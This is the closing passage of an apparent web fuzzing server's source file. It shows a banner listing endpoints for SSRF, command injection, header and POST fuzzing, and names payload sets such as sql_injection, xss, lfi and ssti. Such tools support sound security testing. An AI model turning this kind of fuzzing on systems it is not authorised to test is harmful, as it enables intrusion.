║  POST /api/fuzz/ssrf       - SSRF fuzz                   ║
║  POST /api/fuzz/command    - Command Injection fuzz      ║
║  POST /api/fuzz/header     - Header fuzzing              ║
║  POST /api/fuzz/post       - POST data fuzzing           ║
║  GET  /api/session         - Get session results         ║
║  GET  /api/sessions        - List all sessions           ║
║  POST /api/session/stop    - Stop running session        ║
║  GET  /api/dashboard       - Statistics dashboard        ║
╠═══════════════════════════════════════════════════════════╣
║  Payload Sets:                                            ║
║  path_traversal, sql_injection, xss,                     ║
║  command_injection, common_files, numbers,               ║
║  characters, fuzzdb_paths, fuzzdb_params,                ║
║  lfi, ssrf, open_redirect, ssti,                         ║
║  user_agents, headers, all                               ║
╚═══════════════════════════════════════════════════════════╝
`);

export default server;
